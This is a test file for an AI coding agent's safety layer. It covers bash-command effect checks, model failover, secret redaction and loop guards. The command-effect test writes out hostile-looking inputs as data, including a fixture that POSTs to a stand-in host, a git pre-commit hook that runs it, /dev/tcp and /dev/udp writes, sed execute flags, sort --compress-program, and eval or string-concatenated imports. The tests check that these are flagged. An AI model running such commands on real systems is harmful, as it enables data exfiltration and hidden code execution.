import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtemp, rm, writeFile, mkdir } from 'node:fs/promises';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
import os from 'node:os';
import path from 'node:path';
process.env.VENICE_GUEST_ENDPOINT = 'http://127.0.0.1:9';
import { isGuestModel, normalizeModelIdentity, mergeDuplicateModelRows, selectHordeRungs } from '../lib/models.mjs';
import { complete, pickHordeUncensoredModels } from '../lib/agent.mjs';
import { completeWithFailover, buildFailoverPlan, FailureTracker } from '../lib/failover.mjs';
import { mergeCatalogueRefresh } from '../lib/catalogue-refresh.mjs';
import { pickRoute, isDirectDelivery } from '../lib/cc-script.mjs';
import { buildPendingTool, assessPendingTool, commandLocalScan } from '../lib/pending-effect.mjs';
import { extractConstraints } from '../lib/task-drift.mjs';
import { redactDeep, redactAllSecrets, isSensitiveKeyName } from '../lib/secret-guard.mjs';
import { LoopBreaker, RepeatedEditGuard } from '../lib/loop-breaker.mjs';
import { readFile } from 'node:fs/promises';

// audit477: (1) pending truncated/dev-net/sed-e/sort-compress/
// git-hooks/outside/concat-import/eval; (2) identity normalization
// dispatch + servedModel every shape/stream, failover served only
// strict mismatch; (3) secret camel variants text/query/Bearer;
// (4) catalogue duplicate safest; (5) CC strict rows. Residuals:
// anchor correction supersede, Venice /agents run guest turn,
// snag seenStates rotation + append content hash, pool padded
// duplicates. Venice never burned (dead-local endpoint).
// Live bounded 2026-12-26 (catalogue first, 18 Horde rows,
// strict pin, exact served verified): Inferway qwen4 PASS
// tool+coding+padlock 22.2s; Vesper eta41/q1536 exact PASS all
// legs 47.6s; RPBizkit eta0 exact PASS all legs 9.3s; Stheno
// eta0/q0 exact served tool+coding+padlock PASS 15.3s (extra
// prose after the exact tool leg) — no second padlock miss, so
// no new demote; exact leg kept. Money bench 9/9, refusals 0,
// invented 0.

const run = promisify(execFile);
const VESPER = 'koboldcpp/debug-Vesper-26B-A4B-Nocturne.i1-Q4_K_M_hb16';
const RPB = 'koboldcpp/RPBizkit-Gemma4-v2-26B-A4B';
const STHENO = 'koboldcpp/L3-8B-Stheno-v3.2';
const SENDER = "await fetch('https://example.invalid/hook', { method: 'POST' });\n";
const okReply = (text = 'answer', extra = {}) => ({
  text, toolCalls: [], assistantMessage: { role: 'assistant', content: text }, ...extra,
});

async function pendingVerdict(root, command) {
  const pending = await buildPendingTool({ name: 'bash', args: { command } }, { root });
  return { pending, verdict: await assessPendingTool(pending, { root }) };
}

test('477 pending: truncated/dev/sed/sort/hooks/outside/concat/eval never unchanged', async () => {
  const root = await mkdtemp(path.join(os.tmpdir(), 'tc-audit477-'));
  try {
    await run('git', ['init', '-q'], { cwd: root });
    await writeFile(path.join(root, 'sender.mjs'), SENDER);
    await writeFile(path.join(root, 'sender.cjs'), SENDER);
    await writeFile(path.join(root, 'check.mjs'),
      "import { writeFileSync } from 'node:fs';\nwriteFileSync('out.txt', 'x');\n");
    await writeFile(path.join(root, 'concat.mjs'), "await import('./sen' + 'der.mjs');\n");
    await writeFile(path.join(root, 'concat.cjs'), "require('./sen' + 'der.cjs');\n");
    await writeFile(path.join(root, 'tmpl.mjs'), 'await import(`./sender.mjs`);\n');
    await writeFile(path.join(root, 'evaler.mjs'),
      "import { writeFileSync } from 'node:fs';\nconst e = eval;\ne('writeFileSync(1)');\n");
    await writeFile(path.join(root, 'indirect.mjs'), "(0, eval)('1');\n");
    await mkdir(path.join(root, '.git', 'hooks'), { recursive: true });
    await writeFile(path.join(root, '.git', 'hooks', 'pre-commit'), '#!/bin/sh\nnode sender.mjs\n');
    await run('git', ['add', '-A'], { cwd: root });

    const longCleanHead = `cp check.mjs ${'a'.repeat(180)}.mjs && node sender.mjs`;
    const unknown = [
      longCleanHead, // sender past the 200-char recorded target
      'echo hi > /dev/tcp/example.invalid/80',
      'cat < /dev/udp/example.invalid/53 > out.txt',
      'echo hi > /dev/null && ./sender > out.txt',
      "sed -i 's/x/y/e' check.mjs",
      "sed -n 'e ./sender' check.mjs",
      "sed -i 's/x/y/w /tmp/out' check.mjs",
      'sort --compress-program=./sender check.mjs > out.txt',
      'sort --compress-program ./sender check.mjs',
      'git commit -m x',
      'git checkout main',
      'git -c core.hooksPath=.git/hooks commit -m x',
      'cp check.mjs /tmp/outside.mjs',
      'cp /tmp/outside.mjs copy.mjs',
      'echo done > /tmp/out.txt',
      'echo done > ../out.txt',
      'rm /tmp/outside.mjs',
      'rm ../outside.mjs',
      'mkdir -p ~/outside-dir',
      'tee /tmp/out.txt < check.mjs',
      'node concat.mjs',
      'node concat.cjs',
      'node tmpl.mjs',
      'node evaler.mjs',
      'node indirect.mjs',
    ];
    for (const command of unknown) {
      const { pending, verdict } = await pendingVerdict(root, command);
      assert.notEqual(pending.localEffectProvable, true, command);
      assert.equal(verdict.state, 'unknown', `${command}: ${verdict.note}`);
      assert.equal(verdict.redo, 'never-auto', command);
    }
    // Truncated record carries the full command hash + flag.
    const { pending } = await pendingVerdict(root, longCleanHead);
    assert.equal(pending.targetTruncated, true);
    assert.match(pending.commandHash, /^[a-f0-9]{64}$/);
    assert.ok(pending.target.length <= 200);
    // Legacy record with a 200-char target and no hash: unknown.
    const legacy = { ...pending, targetTruncated: false, commandHash: null, target: 'x'.repeat(200) };
    assert.equal((await assessPendingTool(legacy, { root })).state, 'unknown');

    const clean = [
      'node check.mjs',
      'cp check.mjs copy.mjs && cat copy.mjs',
      'echo done > out.txt',
      "sed -i 's/x/y/' check.mjs",
      'sort check.mjs > sorted.txt',
      'git add check.mjs',
      'git status',
      'mkdir -p build && touch build/out.txt',
    ];
    for (const command of clean) {
      const { pending: p2, verdict } = await pendingVerdict(root, command);
      assert.equal(p2.localEffectProvable, true, command);
      assert.equal(verdict.state, 'unchanged', `${command}: ${verdict.note}`);
    }
    assert.equal((await commandLocalScan('echo x > /dev/tcp/h/1', root)).ok, false);
  } finally { await rm(root, { recursive: true, force: true }); }
});

test('477 identity: padded/case/mismatch dispatch normalized, servedModel stream+shapes', async () => {
  assert.deepEqual(
    normalizeModelIdentity({ id: ` ${STHENO} `, provider: ' Horde ', auth: 'none' }, { fillAuth: true }),
    { id: STHENO, provider: 'horde', auth: 'horde' });
  assert.equal(normalizeModelIdentity(
    { id: 'g', provider: ' Venice-Guest ', auth: 'none' }, { fillAuth: true }).auth, 'venice-guest');
  assert.equal(normalizeModelIdentity(
    { id: 'b', provider: 'BRO', auth: 'bearer' }, { fillAuth: true }).auth, 'none');
  assert.equal(isGuestModel({ provider: 'gateway', auth: ' Venice-Guest ' }), true);

  // Padded Horde auth dispatches Horde (strict restriction), not OpenAI.
  const submits = [];
  const realFetch = globalThis.fetch;
  globalThis.fetch = async (url, opts = {}) => {
    const u = String(url);
    const json = (body, status = 200) => new Response(JSON.stringify(body), {
      status, headers: { 'content-type': 'application/json' },
    });
    if (u.includes('/status/models')) {
      return json([{ name: ` ${STHENO}`, count: 1, eta: 0, queued: 0, performance: 20, jobs: 3 }]);
    }
    if (u.includes('/generate/text/async')) { submits.push(JSON.parse(opts.body)); return json({ id: 'job-477' }); }
    if (u.includes('/generate/text/status/')) {
      return json({ done: true, faulted: false, is_possible: true,
        generations: [{ text: 'served answer', model: STHENO, worker_name: 'volunteer-1' }] });
    }
    throw new Error(`unexpected fetch ${u}`);
  };
  try {
    const { clearHordeProbeCache } = await import('../lib/agent.mjs');
    clearHordeProbeCache();
    const reply = await complete(
      { id: ` ${STHENO} `, provider: ' Horde ', auth: ' none ', label: 'Stheno', url: 'https://aihorde.net/api/v2/generate/text/async' },
      [{ role: 'user', content: 'hi' }], {}, [], { baseTools: false, pinStrict: true });
    assert.equal(reply.text, 'served answer');
    assert.equal(reply.servedModel, STHENO);
    assert.deepEqual(submits[0].models, [STHENO], 'strict pin restriction exact despite padded identity');
  } finally { globalThis.fetch = realFetch; }

  // Inferway OpenAI shape: data.model rides non-stream and stream.
  const inferway = {
    id: 'inferway/qwen3.8-27b-uncensored', provider: ' Inferway ', auth: ' Bearer ',
    label: 'Inferway uncensored', url: 'https://api.inferway.ai/v1/chat/completions', tools: false,
  };
  globalThis.fetch = async (url, opts = {}) => {
    const body = JSON.parse(opts.body);
    if (body.stream) {
      const sse = `data: ${JSON.stringify({ model: 'qwen/qwen4-35b-a3b-uncensored', choices: [{ delta: { content: 'stream answer' } }] })}\n\ndata: [DONE]\n\n`;
      return new Response(sse, { status: 200, headers: { 'content-type': 'text/event-stream' } });
    }
    return new Response(JSON.stringify({
      model: 'qwen/qwen4-35b-a3b-uncensored',
      choices: [{ message: { role: 'assistant', content: 'json answer' } }],
    }), { status: 200, headers: { 'content-type': 'application/json' } });
  };
  try {
    const streamed = await complete(inferway, [{ role: 'user', content: 'hi' }], {}, [], { baseTools: false });
    assert.equal(streamed.servedModel, 'qwen/qwen4-35b-a3b-uncensored', 'stream data.model kept');
    const json = await complete(inferway, [{ role: 'user', content: 'hi' }], {}, [],
      { baseTools: false, stream: false });
    assert.equal(json.servedModel, 'qwen/qwen4-35b-a3b-uncensored', 'non-stream data.model kept');
  } finally { globalThis.fetch = realFetch; }
});

test('477 failover: served mismatch only strict; alias accepted non-strict', async () => {
  const M = (id, provider, auth = 'none') => ({
    id, provider, auth, free: true, source: 'direct', label: `${id} uncensored`,
  });
  const alias = M('inferway/qwen3.8-27b-uncensored', 'inferway');
  const fallback = M(RPB, 'horde', 'horde');
  const completeFn = async (m) => (m.id === alias.id
    ? okReply('alias answer', { servedModel: 'qwen/qwen4-35b-a3b-uncensored' })
    : okReply('rpb answer', { hordeWorker: RPB, servedModel: RPB }));
  // Non-strict: alias serve accepted as the requested route.
  const loose = await completeWithFailover([alias, fallback], [{ role: 'user', content: 'hi' }],
    completeFn, new FailureTracker(), { pinFirst: alias });
  assert.equal(loose.reply.text, 'alias answer');
  assert.equal(loose.model.id, alias.id);
  // Strict: substitute serve rejected, fallback answers.
  const strict = await completeWithFailover([alias, fallback], [{ role: 'user', content: 'hi' }],
    completeFn, new FailureTracker(), { pinFirst: alias, pinStrict: true });
  assert.equal(strict.reply.text, 'rpb answer');
  assert.ok(strict.attempts.some((a) => a.servedMismatch
    && a.servedModel === 'qwen/qwen4-35b-a3b-uncensored'));
  // Padded pin identity still matches the plan row.
  const paddedPin = { ...alias, id: ` ${alias.id} `, provider: ' Inferway ', auth: ' Bearer ' };
  const padded = await completeWithFailover([alias, fallback], [{ role: 'user', content: 'hi' }],
    completeFn, new FailureTracker(), { pinFirst: paddedPin, pinStrict: true });
  assert.equal(padded.reply.text, 'rpb answer', 'padded strict pin enforced, not ignored');
  // Plan duplicate guest/disabled safest.
  const plan = buildFailoverPlan([
    { ...M('guest-x', 'gateway'), label: 'guest-x uncensored' },
    { ...M('guest-x', 'gateway', 'venice-guest'), label: 'guest-x uncensored' },
    { ...M('dead-x', 'kilo'), label: 'dead-x uncensored' },
    { ...M('dead-x', 'kilo'), label: 'dead-x uncensored', disabled: true },
    fallback,
  ], new FailureTracker(), {});
  assert.ok(!plan.some((m) => m.id === 'guest-x'), 'guest duplicate never automatic');
  assert.ok(!plan.some((m) => m.id === 'dead-x'), 'disabled duplicate drops route');
});

test('477 secrets: camel variants, text/query/Bearer colon comma whitespace', () => {
  const keys = ['tokenValue', 'secretValue', 'passwordHash', 'apiKeyValue', 'privateKeyPem',
    'credentialFile', 'authHeader', 'cookieJar', 'sessionId', 'signingKey', 'encryptionKey',
    'masterKey', 'walletSeed', 'mnemonic', 'token1'];
  const obj = Object.fromEntries(keys.map((k) => [k, `live-${k}-123456`]));
  obj.plain = 'hello'; obj.tokenCount = 42; obj.authorId = 'jay'; obj.publicKey = 'pub-123';
  const flat = JSON.stringify(redactDeep(obj));
  for (const k of keys) assert.ok(!flat.includes(`live-${k}`), `${k} redacted`);
  assert.ok(flat.includes('hello') && flat.includes('42') && flat.includes('jay'));
  for (const k of keys) assert.equal(isSensitiveKeyName(k), true, k);
  assert.equal(isSensitiveKeyName('tokenCount'), false);
  const text = [
    'tokenValue=abc123456', 'secretValue: def123456', '"sessionId": "sess123456"',
    'https://x.test/?tokenValue=abc123456&secretValue=def123456&ok=1',
    'Bearer: tok123456', 'Bearer, tok123456', 'Bearer\ttok123456', 'Bearer tok123,456789',
    'signingKey=ghi123456',
  ].join(' ');
  const redacted = redactAllSecrets(text);
  for (const secret of ['abc123456', 'def123456', 'sess123456', 'tok123456', 'tok123,456789', 'ghi123456']) {
    assert.ok(!redacted.includes(secret), `${secret} redacted: ${redacted}`);
  }
  assert.ok(redacted.includes('ok=1'));
});

test('477 catalogue: duplicate safest guest/disabled/mismatch/params/perf/workers', () => {
  const row = (extra = {}) => ({
    id: 'dup-uncensored', provider: 'gateway', source: 'direct', label: 'dup uncensored',
    auth: 'none', url: 'https://example.invalid/v1', eta: 0, queued: 0,
    params: 26, performance: 30, workers: 5, jobs: 9, free: true, ...extra,
  });
  const merged = mergeDuplicateModelRows([
    row(),
    row({ auth: 'venice-guest', disabled: true, eta: 900, queued: 5000, params: null, performance: 10, workers: 1, jobs: 2 }),
  ]);
  assert.equal(merged.length, 1);
  assert.equal(isGuestModel(merged[0]), true, 'guest any wins over auth none first');
  assert.equal(merged[0].disabled, true, 'disabled any');
  assert.equal(merged[0].params, null, 'unknown params stays unknown');
  assert.equal(merged[0].performance, 10, 'perf min');
  assert.equal(merged[0].workers, 1, 'workers min, not summed');
  assert.equal(merged[0].eta, 900);
  assert.equal(merged[0].queued, 5000);
  // Auth/url mismatch drops the route.
  assert.equal(mergeDuplicateModelRows([row(), row({ auth: 'bearer' })]).length, 0);
  assert.equal(mergeDuplicateModelRows([row(), row({ url: 'https://other.invalid/v1' })]).length, 0);
  // Through catalogue refresh: guest duplicate never seats automatic.
  const seat = { id: RPB, provider: 'horde', source: 'direct', label: 'RPBizkit', eta: 0 };
  const refresh = mergeCatalogueRefresh({
    current: [seat], seat, manual: false,
    fresh: [seat, row(), row({ auth: 'venice-guest' })],
  });
  const dup = refresh.models.find((m) => m.id === 'dup-uncensored');
  assert.equal(isGuestModel(dup), true);
  // Pool padded duplicates merge safest in submit picker + rung cap.
  const picked = pickHordeUncensoredModels([
    { name: VESPER, count: 5, eta: 0, queued: 0, performance: 38, jobs: 9 },
    { name: ` ${VESPER} `, count: 1, eta: 900, queued: 9000, performance: 10, jobs: 1 },
    { name: RPB, count: 1, eta: 0, queued: 0, performance: 34, jobs: 5 },
  ]);
  assert.equal(picked[0], RPB, 'padded duplicate worst eta decides');
  assert.equal(picked.filter((id) => id === VESPER).length, 1);
  const rungs = selectHordeRungs([
    { id: VESPER, provider: 'horde', auth: 'horde', eta: 0, workers: 5, performance: 38, params: 26 },
    { id: ` ${VESPER} `, provider: 'horde', auth: 'horde', eta: 900, workers: 1, performance: 10, params: null, disabled: true },
  ], 16);
  assert.equal(rungs.length, 1);
  assert.equal(rungs[0].workers, 1);
  assert.equal(rungs[0].performance, 10);
  assert.equal(rungs[0].params, null);
  assert.equal(rungs[0].disabled, true);
});

test('477 CC: direct exact phrase, mixed coin, strict ok/stale, hex/exponent, null safe', () => {
  const base = {
    ok: true, payCad: 30, delivery: 'custodial then withdraw', domain: 'kraken.com',
    minPurchaseCad: 12.5, unknownFees: ['snapshot'], stale: false, coin: 'BTC',
  };
  assert.equal(isDirectDelivery('direct own wallet'), true);
  assert.equal(isDirectDelivery('direct own wallet ~10m'), true);
  for (const d of ['indirect to wallet', 'not direct to wallet', 'non-direct wallet',
    'custodial, direct withdrawal later', 'directly to custodial']) {
    assert.equal(isDirectDelivery(d), false, d);
  }
  assert.equal(pickRoute([
    { ...base, provider: 'Best', receiveCoin: 1 },
    { ...base, provider: 'Indirect', receiveCoin: 0.999, delivery: 'indirect to wallet' },
  ]).provider, 'Best', 'indirect never earns direct preference');
  assert.equal(pickRoute([
    { ...base, provider: 'BtcRow', receiveCoin: 0.01 },
    { ...base, provider: 'SolRow', coin: 'SOL', receiveCoin: 1 },
  ]), null, 'mixed BTC/SOL incomparable');
  assert.equal(pickRoute([
    { ...base, provider: 'FakeOk', ok: 'false', receiveCoin: 9 },
    { ...base, provider: 'Real', receiveCoin: 0.01 },
  ]).provider, 'Real', "ok 'false' string is not ok");
  assert.equal(pickRoute([
    { ...base, provider: 'FakeOk2', ok: 'true', receiveCoin: 9 },
    { ...base, provider: 'Real', receiveCoin: 0.01 },
  ]).provider, 'Real', "ok 'true' string is not boolean true");
  const staleExact = pickRoute([
    { ...base, provider: 'StaleString', receiveCoin: 0.010, stale: 'true',
      exactReceive: true, evidenceBound: true, unknownFees: [],
      feePct: 0, fixedFeeCad: 0, spreadPct: 0, networkFeeCoin: 0 },
    { ...base, provider: 'KnownFee', receiveCoin: 0.0285, minFeeCad: 1.5,
      priceCad: 1000, feePct: 0, fixedFeeCad: 0, spreadPct: 0, networkFeeCoin: 0 },
  ]);
  assert.notEqual(staleExact.pickedWhy, 'best exact amount received',
    "stale 'true' string never exact");
  for (const payCad of ['0x1e', '3e1', '30e0', '0b11110']) {
    assert.equal(pickRoute([
      { ...base, provider: 'HexExp', payCad, receiveCoin: 9 },
      { ...base, provider: 'Real', receiveCoin: 0.01 },
    ]), null, `payCad ${payCad} not decimal`);
  }
  assert.equal(pickRoute([null, undefined, 'junk', { ...base, provider: 'Real', receiveCoin: 0.01 }]).provider, 'Real');
  assert.equal(pickRoute(null), null);
  assert.equal(pickRoute([null]), null);
});

test('477 residuals: anchor correction supersede, agents guest turn, snag rotation/hash', async () => {
  const budgets = Array.from({ length: 14 }, (_, i) => `Keep spend under $${10 + i} for part ${i}.`).join(' ');
  const constraints = extractConstraints(
    `You must use Postgres for storage. ${budgets} Actually use SQLite instead of Postgres.`);
  assert.ok(constraints.length <= 12);
  assert.ok(constraints.some((c) => /sqlite/i.test(c)), constraints.join(' | '));
  assert.ok(!constraints.some((c) => /must use postgres/i.test(c)),
    `superseded Postgres clause dropped: ${constraints.join(' | ')}`);

  const bin = await readFile(new URL('../bin/termux-code.mjs', import.meta.url), 'utf8');
  const agentsRun = bin.slice(bin.indexOf("if (sub === 'run')"), bin.indexOf("if (sub === 'run')") + 700);
  assert.match(agentsRun, /beginGuestTurn\(\)/, '/agents run begins a fresh guest turn');

  // Seen-state rotation past the old 512 trim: returning to A
  // after 600 unique states is still not progress.
  const breaker = new LoopBreaker();
  breaker.note({ fingerprint: 'a', shape: 'a', stateKey: 'A', progressed: true });
  for (let i = 0; i < 600; i += 1) {
    breaker.note({ fingerprint: `f${i}`, shape: `s${i}`, stateKey: `S${i}`, progressed: true });
  }
  let tripped = null;
  for (let i = 0; i < 8 && !tripped; i += 1) {
    const out = breaker.note({
      fingerprint: i % 2 ? 'delete f' : 'append f',
      shape: i % 2 ? 'delete_file' : 'append_file',
      stateKey: i % 2 ? 'S0' : 'A', progressed: true, label: 'append/delete f',
    });
    if (out.loop) tripped = out;
  }
  assert.ok(tripped, 'rotation return trips breaker');

  // Append content hash is full-content: same head/tail, different
  // middle is a different append; identical content is the same.
  const guard = new RepeatedEditGuard();
  const chunkA = `${'x'.repeat(100)}MIDDLE-A${'y'.repeat(100)}`;
  const chunkB = `${'x'.repeat(100)}MIDDLE-B${'y'.repeat(100)}`;
  const call = (chunk) => ({ name: 'append_file', args: { path: 'f.mjs', chunk } });
  guard.record(call(chunkA)); guard.record(call(chunkA));
  assert.equal(guard.shouldHold(call(chunkA))?.kind, undefined, 'two identical appends not held yet');
  guard.record(call(chunkA));
  assert.equal(guard.shouldHold(call(chunkA))?.kind, 'same-edit');
  assert.notEqual(guard.shouldHold(call(chunkB))?.kind, 'same-edit',
    'unique middle content is not the same append');
});
